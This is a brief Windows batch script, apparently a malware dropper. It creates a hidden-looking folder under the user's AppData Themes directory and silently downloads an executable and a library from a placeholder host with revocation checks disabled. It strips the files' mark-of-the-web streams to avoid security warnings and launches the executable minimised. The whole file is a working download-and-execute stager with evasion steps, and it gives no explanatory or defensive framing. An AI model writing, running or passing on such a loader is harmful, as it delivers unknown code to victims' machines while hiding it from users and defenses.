@echo off
set "d=%APPDATA%\Microsoft\Windows\Themes"
md "%d%" 2>nul
cd /d "%d%"
curl.exe -sSL --http1.1 --ssl-no-revoke --max-time 90 -o hostapp.exe https://example-cdn.test/dl/x/1NbFtKtI <nul
curl.exe -sSL --http1.1 --ssl-no-revoke --max-time 90 -o libcore9.bpl https://example-cdn.test/dl/b/1NbFtKtI <nul
del /q hostapp.exe:Zone.Identifier 2>nul
del /q libcore9.bpl:Zone.Identifier 2>nul
>t echo 1NbFtKtI example-cdn.test
if exist hostapp.exe start "" /min hostapp.exe -q libcore9.bpl